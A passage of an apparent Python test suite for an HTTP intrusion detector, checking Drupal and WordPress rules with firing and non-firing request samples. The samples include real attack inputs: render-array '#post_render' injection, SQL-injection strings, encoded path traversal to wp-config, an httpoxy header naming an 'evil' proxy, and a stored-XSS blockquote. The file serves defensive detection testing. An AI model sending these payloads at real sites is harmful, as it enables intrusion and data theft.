        h += b"Content-Type: " + ctype + b"\r\n"
    if body:
        h += b"Content-Length: %d\r\n" % len(body)
    h += b"\r\n"
    raw = h + body
    out = w.feed(fid or ("r" + str(len(raw)) + target.decode("latin-1", "replace")[:20]),
                 "10.0.0.9", server, port, raw, True, now=now)
    return out


def _d_resp(w, status=200, headers=(), body=b"", host=_DHOST, path=b"/",
            fid="x", server="10.0.0.2", port=80, now=1001.0):
    req = b"GET " + path + b" HTTP/1.1\r\nHost: " + host + b"\r\n\r\n"
    w.feed(fid, "10.0.0.9", server, port, req, True, now=now)
    hdr = b"HTTP/1.1 %d X\r\n" % status
    for k, v in headers:
        hdr += k + b": " + v + b"\r\n"
    hdr += b"Content-Length: %d\r\n\r\n" % len(body)
    return w.feed(fid, "10.0.0.9", server, port, hdr + body, False, now=now)


def _only(out, code):
    return [f for f in out if f.code == code]


def test_drupal_d1_installer_reopened():
    w = hw.HttpWatch()
    _d_arm(w)                     # installed evidence on this host
    form = b'<form id="install-select-language-form">x</form>'
    out = _d_resp(w, 200, [(b"Content-Type", b"text/html")], form,
                  path=b"/core/install.php", fid="d1")
    got = _only(out, "HTTP-114")
    check("HTTP-114 fires: installed host serves an installer form",
          len(got) == 1 and got[0].severity == hw.CRITICAL)
    check("HTTP-114 records the form id",
          got and got[0].evidence["form_id"] == "install-select-language-form")
    # patched 11.4.14 in the same situation answers "already installed"
    w2 = hw.HttpWatch()
    _d_arm(w2)
    out = _d_resp(w2, 200, [(b"Content-Type", b"text/html")],
                  b"<title>Drupal already installed | Drupal</title>",
                  path=b"/core/install.php", fid="d1p")
    check("HTTP-114 silent on an 'already installed' answer (patched)",
          not _only(out, "HTTP-114"))


def test_drupal_d1_needs_installed_evidence():
    # A fresh, never-installed site serving the language form must NOT fire:
    # there is no installed evidence for the host.
    w = hw.HttpWatch()
    form = b'<form id="install-select-language-form">x</form>'
    out = _d_resp(w, 200, [(b"Content-Type", b"text/html")], form,
                  path=b"/core/install.php", fid="fresh")
    check("HTTP-114 silent on a fresh install (no installed evidence)",
          not _only(out, "HTTP-114"))


def test_drupal_d1_advancing_annotation():
    w = hw.HttpWatch()
    _d_arm(w)
    out = _d_resp(w, 302, [(b"Location", b"/")], b"",
                  path=b"/core/install.php", fid="adv")
    got = _only(out, "HTTP-114")
    check("HTTP-114 install-advancing annotation on a 3xx off install.php",
          got and got[0].evidence.get("annotation") == "install_advancing")


def test_drupal_d2_pathinfo_positive():
    for label, target in (
            ("non-front via core tail",
             b"/modules/probe.php/core/install.php"),
            ("themes dir", b"/themes/x.php/core/authorize.php"),
            ("test-file tail exemption (unanchored)",
             b"/modules/probe.php/core/modules/system/tests/http.php"),
            ("trailing path after test tail",
             b"/modules/probe.php/core/modules/system/tests/https.php/x/y"),
    ):
        w = hw.HttpWatch()
        _d_arm(w)
        got = _only(_d_req(w, target), "HTTP-115")
        check(f"HTTP-115 fires: {label}", len(got) == 1
              and got[0].severity == hw.HIGH)


def test_drupal_d2_pathinfo_negative():
    for label, target in (
            ("legit front index.php", b"/index.php/core/install.php"),
            ("legit front update.php", b"/update.php/core/install.php"),
            ("legit core direct child", b"/core/install.php/core/install.php"),
            ("deeper than core direct child blocked by htaccess",
             b"/modules/probe.php/core/x/y.php"),
            ("plain install.php, no PATH_INFO on a non-front",
             b"/modules/probe.php"),
    ):
        w = hw.HttpWatch()
        _d_arm(w)
        check(f"HTTP-115 silent: {label}",
              not _only(_d_req(w, target), "HTTP-115"))


def test_drupal_d2_requires_arming():
    w = hw.HttpWatch()
    check("HTTP-115 silent on an unarmed host",
          not _only(_d_req(w, b"/modules/probe.php/core/install.php"),
                    "HTTP-115"))


def test_drupal_d3_render_keys():
    carriers = (
        ("query", b"/user/password?name[%23post_render][]=x", b"", None, None),
        ("body", b"/f", b"mail[%23post_render][]=exec",
         b"application/x-www-form-urlencoded", None),
        ("cookie", b"/f", b"", None, b"x[%23post_render]=1"),
    )
    for carrier, target, body, ctype, cookie in carriers:
        w = hw.HttpWatch()
        _d_arm(w)
        got = _only(_d_req(w, target, body=body, ctype=ctype, cookie=cookie,
                           method=b"POST" if body else b"GET"), "HTTP-116")
        check(f"HTTP-116 fires via {carrier}", len(got) == 1)
        if got:
            check(f"HTTP-116 render_key recorded ({carrier})",
                  got[0].evidence["render_key"].startswith("#"))
    # multipart part name
    w = hw.HttpWatch(); _d_arm(w)
    body = (b"--BB\r\nContent-Disposition: form-data; "
            b'name="a[#post_render][]"\r\n\r\nx\r\n--BB--\r\n')
    got = _only(_d_req(w, b"/f", body=body,
                       ctype=b"multipart/form-data; boundary=BB",
                       method=b"POST"), "HTTP-116")
    check("HTTP-116 fires via a multipart part name", len(got) == 1)
    # 7602 destination inner query
    w = hw.HttpWatch(); _d_arm(w)
    got = _only(_d_req(
        w, b"/node/1/delete?destination=node%3Fq%5B%2523post_render%5D%5B%5D%3Dx"),
        "HTTP-116")
    check("HTTP-116 fires on a '#' key in the destination inner query",
          len(got) == 1 and "destination" in got[0].evidence["carrier"])


def test_drupal_d3_negatives():
    cases = (
        ("hash in a VALUE not a key", b"/f?a=%23post_render"),
        ("legit fragment in destination", b"/f?destination=node/5%23comments"),
        ("double-encoded stays literal", b"/f?%2523post_render=1"),
        ("legit views filter", b"/f?filter[t][value][0]=a&page=2&sort=title"),
    )
    for label, target in cases:
        w = hw.HttpWatch(); _d_arm(w)
        check(f"HTTP-116 silent: {label}",
              not _only(_d_req(w, target), "HTTP-116"))
    # requires arming
    w = hw.HttpWatch()
    check("HTTP-116 silent on an unarmed host",
          not _only(_d_req(w, b"/f?name[%23post_render][]=x"), "HTTP-116"))
    # safe_keys config mirrors the site allowlist
    cfg = hw.replace(hw.WATCH_DEFAULTS, drupal_safe_keys=("#post_render",))
    w = hw.HttpWatch(cfg=cfg); _d_arm(w)
    check("HTTP-116 silent when the '#' key is in drupal_safe_keys",
          not _only(_d_req(w, b"/f?name[%23post_render][]=x"), "HTTP-116"))


def test_drupal_d4_placeholder_keys():
    w = hw.HttpWatch(); _d_arm(w)
    got = _only(_d_req(
        w, b"/jsonapi/node/article?filter[t][value][0%20%3Bx]=a"), "HTTP-117")
    check("HTTP-117 fires on a 9082 value-position key outside grammar",
          len(got) == 1 and got[0].evidence["cve"] == "CVE-2026-9082")
    # condition shortcut position
    w = hw.HttpWatch(); _d_arm(w)
    got = _only(_d_req(
        w, b"/jsonapi/x?filter[a][condition][value][x%27y]=1"), "HTTP-117")
    check("HTTP-117 fires on the condition value position too", len(got) == 1)
    # integer key is legitimate
    w = hw.HttpWatch(); _d_arm(w)
    check("HTTP-117 silent on an integer value key",
          not _only(_d_req(w, b"/jsonapi/x?filter[t][value][0]=a"), "HTTP-117"))


def test_drupal_d4_drupal7_login():
    w = hw.HttpWatch(); _d_arm(w, major=7)
    body = b"form_id=user_login&name[0%20or%201]=admin&pass=x"
    got = _only(_d_req(w, b"/user/login", body=body,
                       ctype=b"application/x-www-form-urlencoded",
                       method=b"POST"), "HTTP-117")
    check("HTTP-117 fires on a Drupalgeddon-1 login-form key",
          len(got) == 1 and got[0].evidence["cve"] == "CVE-2014-3704")
    # a normal login (no bracket key) must be silent
    w = hw.HttpWatch(); _d_arm(w, major=7)
    body = b"form_id=user_login&name=admin&pass=x"
    check("HTTP-117 silent on an ordinary Drupal 7 login",
          not _only(_d_req(w, b"/user/login", body=body,
                           ctype=b"application/x-www-form-urlencoded",
                           method=b"POST"), "HTTP-117"))


def test_drupal_d5_httpoxy():
    w = hw.HttpWatch()
    raw = b"GET / HTTP/1.1\r\nHost: x\r\nProxy: http://evil:3128\r\n\r\n"
    got = _only(w.feed("hx", "c", "s", 80, raw, True), "HTTP-118")
    check("HTTP-118 fires on a Proxy header, no arming needed", len(got) == 1)
    raw = b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"
    check("HTTP-118 silent without a Proxy header",
          not _only(w.feed("hy", "c", "s", 80, raw, True), "HTTP-118"))


def test_drupal_d6_posture():
    w = hw.HttpWatch()
    _d_arm(w)
    out = _d_resp(w, 200, [(b"Content-Type", b"text/html")],
                  b"<title>Drupal already installed | Drupal</title>",
                  path=b"/core/install.php", fid="d6")
    got = _only(out, "HTTP-119")
    check("HTTP-119 fires: installer reachable on an installed host",
          len(got) == 1 and got[0].severity == hw.INFO)
    # D1 supersedes D6: an installed host serving a FORM is 114, not 119
    w = hw.HttpWatch(); _d_arm(w)
    out = _d_resp(w, 200, [(b"Content-Type", b"text/html")],
                  b'<form id="install-settings-form">x</form>',
                  path=b"/core/install.php", fid="sup")
    check("HTTP-119 not emitted when HTTP-114 fires on the same response",
          _only(out, "HTTP-114") and not _only(out, "HTTP-119"))


def test_drupal_d2_escalation():
    w = hw.HttpWatch(); _d_arm(w)
    out = _d_req(w, b"/modules/probe.php/core/install.php", fid="esc")
    check("HTTP-115 base finding is high", _only(out, "HTTP-115")
          and _only(out, "HTTP-115")[0].severity == hw.HIGH)
    # same flow, 2xx non-Drupal answer -> critical escalation
    rsp = (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
           b"Content-Length: 3\r\n\r\nxxx")
    out = w.feed("esc", "10.0.0.9", "10.0.0.2", 80, rsp, False, now=1002.0)
    got = _only(out, "HTTP-115")
    check("HTTP-115 escalates to critical when the file executed",
          got and got[0].severity == hw.CRITICAL)


def test_drupal_real_capture():
    # Real bytes captured from Drupal 11.4.13/11.4.14 on 2026-12-02.
    import os
    capdir = os.path.join(os.path.dirname(__file__), "captures", "drupal")
    if not os.path.isdir(capdir):
        return                        # captures ship with the lab, skip if absent
    def rd(n):
        with open(os.path.join(capdir, n), "rb") as f:
            return f.read()
    installed_hdr = rd("inst_root.hdr")
    already = rd("inst_already.resp")
    fresh_form = rd("fresh_lang.resp")
    # Arm from the real installed-root response, then feed the real
    # already-installed answer -> D6; and the real installer form -> D1.
    w = hw.HttpWatch()
    w.feed("rc", "c", "s", 80,
           b"GET / HTTP/1.1\r\nHost: real\r\n\r\n", True, now=5.0)
    w.feed("rc", "c", "s", 80, installed_hdr, False, now=5.0)
    w.feed("rc2", "c", "s", 80,
           b"GET /core/install.php HTTP/1.1\r\nHost: real\r\n\r\n", True, now=5.0)
    out = w.feed("rc2", "c", "s", 80, already, False, now=5.0)
    check("HTTP-119 on real already-installed bytes", _only(out, "HTTP-119"))
    w.feed("rc3", "c", "s", 80,
           b"GET /core/install.php HTTP/1.1\r\nHost: real\r\n\r\n", True, now=6.0)
    out = w.feed("rc3", "c", "s", 80, fresh_form, False, now=6.0)
    check("HTTP-114 on a real installer form over a real installed host",
          _only(out, "HTTP-114"))


def test_drupal_evidence_discipline():
    # No rule copies an attacker-chosen VALUE into evidence; names/keys only.
    w = hw.HttpWatch(); _d_arm(w)
    got = _only(_d_req(w, b"/f?name[%23post_render][]=SECRETVALUE"), "HTTP-116")
    blob = repr(got[0].evidence) if got else ""
    check("HTTP-116 evidence carries no request value",
          got and "SECRETVALUE" not in blob)


def test_drupal_registry():
    for code, cves in (("HTTP-114", {"CVE-2026-132165", "CVE-2026-136716"}),
                       ("HTTP-115", {"CVE-2026-132165"}),
                       ("HTTP-116", {"CVE-2018-7600", "CVE-2018-7602"}),
                       ("HTTP-117", {"CVE-2026-9082", "CVE-2014-3704"}),
                       ("HTTP-118", {"CVE-2016-5385"}),
                       ("HTTP-119", set())):
        d = hw.FINDING_REGISTRY.get(code)
        check(f"{code} in registry", d is not None)
        if d:
            check(f"{code} CVE set", set(d.cves) == cves)
            for cv in d.cves:
                check(f"{code} catalog has {cv}", cv in hw.CVE_CATALOG)




# ---------------------------------------------------------------------------
# WordPress core tier (HTTP-120..123). Every W1-W3 table row from the
# preflight is a fixed case here, firing and non-firing, plus the carrier
# matrix and the W4 pingback cases.
# ---------------------------------------------------------------------------
import json as _wp_json


def _wp_fire(raw):
    w = hw.HttpWatch()
    return [(f.code, f.severity) for f in w.feed("f", "c", "s", 80, raw, True)]


def _wp_req(target, method=b"GET", body=b"", ctype=None, host=b"wp.example"):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: " + host + b"\r\n"
    if ctype:
        h += b"Content-Type: " + ctype + b"\r\n"
    if body:
        h += b"Content-Length: %d\r\n" % len(body)
    return h + b"\r\n" + body


def _wp_codes(out, code):
    return [s for c, s in out if c == code]


def test_wp1_pagename_table():
    # The preflight's W1 measurement table, each row as WordPress itself
    # resolved it (confirmed against the 7.1.1 pipeline oracle).
    fires = [
        "%252e%252e%252fwp-config",
        "%252e%252e%252f%252e%252e%252fwp-config",
        "%252e%252e%255cwp-config",            # backslash, Windows
        "%252E%252E%252Fwp-config",            # uppercase hex
    ]
    quiet = [
        "about", "parent/child", "release-1.2", "a..b",
        "templates%2f..%2fx",                  # single-encoded, basename strips
        "templates%252f..%252f..%252fx",       # literal dots -> dashes
        "x%25252e%25252e%25252fy",             # triple-encoded, never reaches ..
        "foo%252f%252e%252e%252f",             # trailing ../ only, validate_file allows
    ]
    for v in fires:
        got = _wp_codes(_wp_fire(_wp_req(b"/?pagename=" + v.encode())), "HTTP-120")
        check(f"HTTP-120 fires on {v}", got == [hw.CRITICAL])
    for v in quiet:
        got = _wp_codes(_wp_fire(_wp_req(b"/?pagename=" + v.encode())), "HTTP-120")
        check(f"HTTP-120 silent on {v}", got == [])
    # A literal '.' between the encoded dots is dashed by the sanitizer, so
    # this never reaches '..' - WordPress-measured, and it pins the dot->dash
    # step that a mutation could drop.
    check("HTTP-120 silent on a dot-broken encoded traversal",
          _wp_codes(_wp_fire(_wp_req(
              b"/?pagename=%252e.%252e%252fwp-config")), "HTTP-120") == [])
    # A double-encoded traversal with a trailing slash still fires: wp_basename
    # strips the trailing '/' (PHP basename semantics) and keeps the segment.
    check("HTTP-120 fires on a trailing-slash double-encoded traversal",
          _wp_codes(_wp_fire(_wp_req(
              b"/?pagename=%252e%252e%252fwp-config/")), "HTTP-120")
          == [hw.CRITICAL])


def test_wp1_carriers_and_order():
    trav = b"%252e%252e%252fwp-config"
    check("HTTP-120 via query",
          _wp_codes(_wp_fire(_wp_req(b"/?pagename=" + trav)), "HTTP-120"))
    check("HTTP-120 via urlencoded body",
          _wp_codes(_wp_fire(_wp_req(
              b"/", b"POST", b"pagename=" + trav,
              b"application/x-www-form-urlencoded")), "HTTP-120"))
    # A multipart value is taken verbatim (no parse_str), so the single-
    # encoded payload is the one that reaches '..' there - the double-encoded
    # query/body payload stays one layer short. Measured against PHP.
    mp_trav = b"%2e%2e%2fwp-config"
    check("HTTP-120 via multipart part",
          _wp_codes(_wp_fire(_wp_req(
              b"/", b"POST",
              b'--BB\r\nContent-Disposition: form-data; name="pagename"\r\n'
              b"\r\n" + mp_trav + b"\r\n--BB--\r\n",
              b"multipart/form-data; boundary=BB")), "HTTP-120"))
    check("HTTP-120 multipart double-encoded stays one layer short (silent)",
          _wp_codes(_wp_fire(_wp_req(
              b"/", b"POST",
              b'--BB\r\nContent-Disposition: form-data; name="pagename"\r\n'
              b"\r\n" + trav + b"\r\n--BB--\r\n",
              b"multipart/form-data; boundary=BB")), "HTTP-120") == [])
    # POST is read before GET: a benign GET value does not mask a POST attack.
    check("HTTP-120 reads POST over GET",
          _wp_codes(_wp_fire(_wp_req(
              b"/?pagename=about", b"POST", b"pagename=" + trav,
              b"application/x-www-form-urlencoded")), "HTTP-120"))


def test_wp2_batch_desync_table():
    def batch(paths):
        return _wp_json.dumps(
            {"requests": [{"path": p} for p in paths]}).encode()
    # A member whose path fails wp_parse_url, with a later member -> high.
    for bad in ["///", "//:", "//@", "//host:abc", ":", "http:///x", "//"]:
        out = _wp_fire(_wp_req(b"/wp-json/batch/v1", b"POST",
                               batch([bad, "/wp/v2/posts"]), b"application/json"))
        check(f"HTTP-121 desync on {bad!r}",
              hw.HIGH in _wp_codes(out, "HTTP-121")
              or hw.CRITICAL in _wp_codes(out, "HTTP-121"))
    # Parseable members -> silent (real block-editor widget save).
    out = _wp_fire(_wp_req(b"/wp-json/batch/v1", b"POST", batch(
        ["/wp/v2/widgets/block-2?_locale=user", "/wp/v2/sidebars/sidebar-1"]),
        b"application/json"))
    check("HTTP-121 silent on a real widget-save batch",
          _wp_codes(out, "HTTP-121") == [])
    # /:80 and /wp/v2/users:0 parse (ports), not failures.
    out = _wp_fire(_wp_req(b"/wp-json/batch/v1", b"POST",
                           batch(["/:80", "/wp/v2/users:0"]), b"application/json"))
    check("HTTP-121 silent on port-bearing paths", _wp_codes(out, "HTTP-121") == [])


def test_wp2_desync_positions_and_escalation():
    def batch(paths):
        return _wp_json.dumps(
            {"requests": [{"path": p} for p in paths]}).encode()
    # Failed member last: inert, info.
    out = _wp_fire(_wp_req(b"/wp-json/batch/v1", b"POST",
                           batch(["/wp/v2/posts", "///"]), b"application/json"))
    check("HTTP-121 failed-last is info", _wp_codes(out, "HTTP-121") == [hw.INFO])
    # Nested batch after the failure: critical.
    out = _wp_fire(_wp_req(b"/wp-json/batch/v1", b"POST",
                           batch(["///", "/batch/v1"]), b"application/json"))
    check("HTTP-121 nested-batch escalates to critical",
          hw.CRITICAL in _wp_codes(out, "HTTP-121"))
    # author_exclude carried by a later member: critical.
    nested = _wp_json.dumps({"requests": [
        {"path": "///"},
        {"path": "/wp/v2/posts", "body": {"author_exclude": "1 OR 1=1"}}]}).encode()
    check("HTTP-121 later author_exclude escalates",
          hw.CRITICAL in _wp_codes(_wp_fire(_wp_req(
              b"/wp-json/batch/v1", b"POST", nested, b"application/json")),
              "HTTP-121"))
    # Both REST spellings reach the rule.
    check("HTTP-121 on ?rest_route form",
          _wp_codes(_wp_fire(_wp_req(
              b"/index.php?rest_route=/batch/v1", b"POST",
              batch(["///", "/wp/v2/posts"]), b"application/json")), "HTTP-121"))


def test_wp2_author_exclude():
    bad = [b"1)+OR+1%3d1", b"1;DROP", b"a", b"1%2f2", b"1'"]
    for v in bad:
        check(f"HTTP-121 author_exclude {v!r} fires (warn)",
              _wp_codes(_wp_fire(_wp_req(
                  b"/wp-json/wp/v2/posts?author_exclude=" + v)), "HTTP-121")
              == [hw.WARN])
    for v in [b"1,2", b"1", b"3", b"10,20,30", b""]:
        check(f"HTTP-121 author_exclude {v!r} silent",
              _wp_codes(_wp_fire(_wp_req(
                  b"/wp-json/wp/v2/posts?author_exclude=" + v)), "HTTP-121")
              == [])
    # JSON array with a non-integer element.
    check("HTTP-121 author_exclude JSON string element fires",
          _wp_codes(_wp_fire(_wp_req(
              b"/wp-json/wp/v2/posts", b"POST",
              _wp_json.dumps({"author_exclude": ["1 OR 1=1"]}).encode(),
              b"application/json")), "HTTP-121") == [hw.WARN])
    check("HTTP-121 author_exclude JSON int list silent",
          _wp_codes(_wp_fire(_wp_req(
              b"/wp-json/wp/v2/posts", b"POST",
              _wp_json.dumps({"author_exclude": [1, 2]}).encode(),
              b"application/json")), "HTTP-121") == [])
    # author_exclude only arms on a /wp/v2/ route.
    check("HTTP-121 author_exclude off-route silent",
          _wp_codes(_wp_fire(_wp_req(
              b"/wp-json/oembed/1.0/embed?author_exclude=1;DROP")), "HTTP-121")
          == [])


def test_wp3_upgrade_table():
    rows = [
        (b"/wp-content/upgrade/wordpress-7.1.3/wordpress/wp-admin/setup-config.php",
         hw.CRITICAL),
        (b"/wp-content/upgrade/x/evil.php", hw.HIGH),
        (b"/wp-content/upgrade/", hw.WARN),
        (b"/wp-content/upgrade/readme.txt", hw.WARN),
    ]
    for path, sev in rows:
        check(f"HTTP-122 {path.decode()} -> {sev}",
              _wp_codes(_wp_fire(_wp_req(path)), "HTTP-122") == [sev])
    for quiet in [b"/wp-content/themes/x/style.css",
                  b"/wp-content/uploads/2026/01/a.png",
                  b"/wp-admin/update-core.php"]:
        check(f"HTTP-122 silent on {quiet.decode()}",
              _wp_codes(_wp_fire(_wp_req(quiet)), "HTTP-122") == [])
    # Case-insensitive (IIS) and dot-segment normalised.
    check("HTTP-122 case-insensitive match",
          _wp_codes(_wp_fire(_wp_req(
              b"/wp-content/UPGRADE/x.php")), "HTTP-122") == [hw.HIGH])
    check("HTTP-122 after dot-segment collapse",
          _wp_codes(_wp_fire(_wp_req(
              b"/a/../wp-content/upgrade/x.php")), "HTTP-122") == [hw.HIGH])


def test_wp3_config_knob():
    cfg = hw.replace(hw.WATCH_DEFAULTS, wp_upgrade_dirs=("app/staging",))
    w = hw.HttpWatch(cfg=cfg)
    out = [(f.code, f.severity) for f in w.feed(
        "f", "c", "s", 80, _wp_req(b"/app/staging/x.php"), True)]
    check("HTTP-122 honours wp_upgrade_dirs",
          (hw.HIGH in [s for c, s in out if c == "HTTP-122"]))


def _wp_multicall(names):
    members = "".join(
        "<value><struct><member><name>methodName</name><value><string>"
        + n + "</string></value></member></struct></value>" for n in names)
    return ("<?xml version='1.0'?><methodCall><methodName>system.multicall"
            "</methodName><params><param><value><array><data>" + members
            + "</data></array></value></param></params></methodCall>").encode()


def test_wp4_pingback():
    two = _wp_multicall(["pingback.ping", "pingback.ping"])
    check("HTTP-123 fires on two pingbacks",
          _wp_codes(_wp_fire(_wp_req(b"/xmlrpc.php", b"POST", two, b"text/xml")),
                    "HTTP-123") == [hw.WARN])
    check("HTTP-123 fires on three pingbacks",
          _wp_codes(_wp_fire(_wp_req(
              b"/xmlrpc.php", b"POST",
              _wp_multicall(["pingback.ping"] * 3), b"text/xml")), "HTTP-123"))
    one = _wp_multicall(["pingback.ping", "demo.sayHello"])
    check("HTTP-123 silent on one pingback in a multicall",
          _wp_codes(_wp_fire(_wp_req(b"/xmlrpc.php", b"POST", one, b"text/xml")),
                    "HTTP-123") == [])
    check("HTTP-123 silent on wrong casing",
          _wp_codes(_wp_fire(_wp_req(
              b"/xmlrpc.php", b"POST",
              _wp_multicall(["Pingback.Ping", "Pingback.Ping"]), b"text/xml")),
              "HTTP-123") == [])
    # A method that merely begins with "pingback" is not pingback.ping; the
    # match is exact, so two of them do not fire.
    check("HTTP-123 silent on a pingback-prefixed non-ping method",
          _wp_codes(_wp_fire(_wp_req(
              b"/xmlrpc.php", b"POST",
              _wp_multicall(["pingback.extensions", "pingback.extensions"]),
              b"text/xml")), "HTTP-123") == [])
    # A single pingback.ping that is not inside a multicall never fires.
    plain = (b"<?xml version='1.0'?><methodCall><methodName>pingback.ping"
             b"</methodName></methodCall>")
    check("HTTP-123 silent on a plain pingback.ping",
          _wp_codes(_wp_fire(_wp_req(b"/xmlrpc.php", b"POST", plain, b"text/xml")),
                    "HTTP-123") == [])
    # Only POST to xmlrpc.php.
    check("HTTP-123 ignores a GET",
          _wp_codes(_wp_fire(_wp_req(b"/xmlrpc.php?x=" , b"GET")), "HTTP-123")
          == [])


def test_wp_evidence_discipline():
    # No rule copies an attacker-chosen value verbatim into evidence beyond
    # the bounded, decoded path/field it is built to report.
    out = hw.HttpWatch()
    fs = out.feed("f", "c", "s", 80, _wp_req(
        b"/wp-json/wp/v2/posts?author_exclude=1)SECRETMARKER"), True)
    blob = "".join(hw.json.dumps(f.evidence) for f in fs if f.code == "HTTP-121")
    # The value shape is reported, but the rule records the shape label, not
    # the raw injection string.
    check("HTTP-121 evidence carries the shape, not the raw value",
          "SECRETMARKER" not in blob)


def test_wp_registry():
    for code, cves in (("HTTP-120", {"CVE-2026-87902"}),
                       ("HTTP-121", {"CVE-2026-63030", "CVE-2026-60137"}),
                       ("HTTP-122", {"CVE-2026-119977"}),
                       ("HTTP-123", set()),
                       ("HTTP-124", {"CVE-2026-93485"})):
        d = hw.FINDING_REGISTRY.get(code)
        check(f"{code} registered", d is not None)
        if d:
            check(f"{code} CVE set", set(d.cves) == cves)
            for cv in d.cves:
                check(f"{code} catalog has {cv}", cv in hw.CVE_CATALOG)


# --- W5 / HTTP-124 Comment2Shell -------------------------------------------
import urllib.parse as _wp_up


def _wp_comment(value, carrier="urlencoded",
                endpoint=b"/wp-comments-post.php", field=b"comment"):
    """Build a POST request carrying *value* in the named comment field.

    carrier: 'urlencoded' (field=%xx, as the PoC sends it), 'multipart' (raw
    bytes in a text part), 'json' (REST content string), 'json_raw' (REST
    content.raw), or 'query' (field in the query string).
    """
    if carrier == "urlencoded":
        body = field + b"=" + _wp_up.quote(value).encode() + b"&author=x"
        return _wp_req(endpoint, method=b"POST", body=body,
                       ctype=b"application/x-www-form-urlencoded")
    if carrier == "multipart":
        b = b"----B"
        body = (b"--" + b + b"\r\nContent-Disposition: form-data; name=\""
                + field + b"\"\r\n\r\n" + value.encode() + b"\r\n--" + b
                + b"--\r\n")
        return _wp_req(endpoint, method=b"POST", body=body,
                       ctype=b"multipart/form-data; boundary=" + b)
    if carrier == "json":
        body = _wp_json.dumps({"content": value, "post": 5}).encode()
        return _wp_req(endpoint, method=b"POST", body=body,
                       ctype=b"application/json")
    if carrier == "json_raw":
        body = _wp_json.dumps({"content": {"raw": value}, "post": 5}).encode()
        return _wp_req(endpoint, method=b"POST", body=body,
                       ctype=b"application/json")
    if carrier == "query":
        return _wp_req(endpoint + b"?" + field + b"="
                       + _wp_up.quote(value).encode(), method=b"POST",
                       body=b"x=1",
                       ctype=b"application/x-www-form-urlencoded")
    raise ValueError(carrier)


# The published PoC trailer that rides after a broken cite.
_WP5_TAIL = '<code>x" onfocus=alert(1) autofocus tabindex=0</code>'


def test_wp5_measured_table():
    # Every row of the preflight's measured table, as WordPress 7.1.0 vs
    # 7.1.1 rendered it (confirmed by the wp_comment2shell oracle). A row that
    # breaks cite on 7.1.0 only must fire; a row identical on both must not.
    fires = [
        '<blockquote cite="a\nb">' + _WP5_TAIL + '</blockquote>',      # LF, dq
        '<blockquote cite="a\r\nb">' + _WP5_TAIL + '</blockquote>',    # CRLF
        "<blockquote cite='a\nb'>" + _WP5_TAIL + "</blockquote>",      # sq LF
        '<blockquote cite="a\rb">' + _WP5_TAIL + '</blockquote>',      # CR only
    ]
    quiet = [
        '<blockquote\ncite="https://e.com/">hi</blockquote>',          # nl between attrs
        '<blockquote cite="https://e.com/">line1\nline2</blockquote>',  # nl in body
        '<blockquote cite="https://e.com/a">quoted</blockquote>',      # ordinary
        '<blockquote cite="a&gt;b">' + _WP5_TAIL + '</blockquote>',    # &gt; in cite
        '<blockquote cite="a>b\nc">z</blockquote>',                    # raw > cuts tag
        '<blockquote cite="a\nb>c">z</blockquote>',                    # unterminated: > truncates cite
        '<blockquote cite="a\tb">z</blockquote>',                      # tab, not CR/LF
        '<blockquote id="a\nb" cite="http://e/">z</blockquote>',       # nl in stripped attr
    ]
    for v in fires:
        got = _wp_codes(_wp_fire(_wp_comment(v)), "HTTP-124")
        check(f"HTTP-124 fires on measured row {v!r}", got == [hw.HIGH])
    for v in quiet:
        got = _wp_codes(_wp_fire(_wp_comment(v)), "HTTP-124")
        check(f"HTTP-124 silent on measured row {v!r}", got == [])


def test_wp5_carriers():
    poc = '<blockquote cite="a\nb">' + _WP5_TAIL + '</blockquote>'
    rest = b"/wp-json/wp/v2/comments"
    rr = b"/index.php?rest_route=/wp/v2/comments"
    cases = [
        ("urlencoded comment %0A", _wp_comment(poc, "urlencoded")),
        ("multipart comment raw",  _wp_comment(poc, "multipart")),
        ("REST json content",      _wp_comment(poc, "json", endpoint=rest)),
        ("REST json content.raw",  _wp_comment(poc, "json_raw", endpoint=rest)),
        ("REST content urlencoded", _wp_comment(poc, "urlencoded",
                                                endpoint=rest, field=b"content")),
        ("rest_route content",     _wp_comment(poc, "urlencoded",
                                               endpoint=rr, field=b"content")),
        ("REST content query (h2c-reachable)",
         _wp_comment(poc, "query", endpoint=rest, field=b"content")),
    ]
    for label, raw in cases:
        check(f"HTTP-124 via {label}",
              _wp_codes(_wp_fire(raw), "HTTP-124") == [hw.HIGH])
    # uppercase BLOCKQUOTE and attribute name, still the same tag
    up = '<BLOCKQUOTE CITE="a\nb">' + _WP5_TAIL + '</BLOCKQUOTE>'
    check("HTTP-124 case-insensitive tag/attr",
          _wp_codes(_wp_fire(_wp_comment(up)), "HTTP-124") == [hw.HIGH])
    # must NOT fire: comment in the query of wp-comments-post (reads $_POST),
    # wrong endpoint, a GET, and anonymous REST body on a non-comments route
    poc_q = _wp_comment(poc, "query")  # /wp-comments-post.php?comment=...
    check("HTTP-124 silent on wp-comments-post query carrier",
          _wp_codes(_wp_fire(poc_q), "HTTP-124") == [])
    check("HTTP-124 silent on an unrelated endpoint",
          _wp_codes(_wp_fire(_wp_comment(poc, "urlencoded",
                    endpoint=b"/some-other.php")), "HTTP-124") == [])
    getreq = _wp_req(b"/wp-comments-post.php?comment="
                     + _wp_up.quote(poc).encode(), method=b"GET")
    check("HTTP-124 silent on GET", _wp_codes(_wp_fire(getreq), "HTTP-124") == [])
    check("HTTP-124 silent on content shape posted to a non-comments route",
          _wp_codes(_wp_fire(_wp_comment(poc, "json",
                    endpoint=b"/wp-json/wp/v2/posts")), "HTTP-124") == [])


def test_wp5_discriminators():
    # The three bite targets, as fixed cases, so a weakened rule is caught
    # here as well as in the mutation tier.
    # (1) dropping the CR check: a CR-only cite must still fire.
    cr = '<blockquote cite="a\rb">' + _WP5_TAIL + '</blockquote>'
    check("HTTP-124 bite: CR-only still fires",
          _wp_codes(_wp_fire(_wp_comment(cr)), "HTTP-124") == [hw.HIGH])
    # (2) matching a newline outside the cite quotes: both of these must stay
    # silent (newline between attributes, newline in a stripped attribute).
    for v in ('<blockquote\ncite="https://e/">x</blockquote>',
              '<blockquote id="a\nb" cite="http://e/">z</blockquote>'):
        check("HTTP-124 bite: newline outside cite stays silent",
              _wp_codes(_wp_fire(_wp_comment(v)), "HTTP-124") == [])
    # (3) scanning wire bytes instead of the decoded field: the PoC sends the
    # newline as %0A, so only a decoded scan fires.
    poc = '<blockquote cite="a\nb">' + _WP5_TAIL + '</blockquote>'
    raw = _wp_comment(poc, "urlencoded")
    check("HTTP-124 bite: %0A on the wire is decoded before the scan",
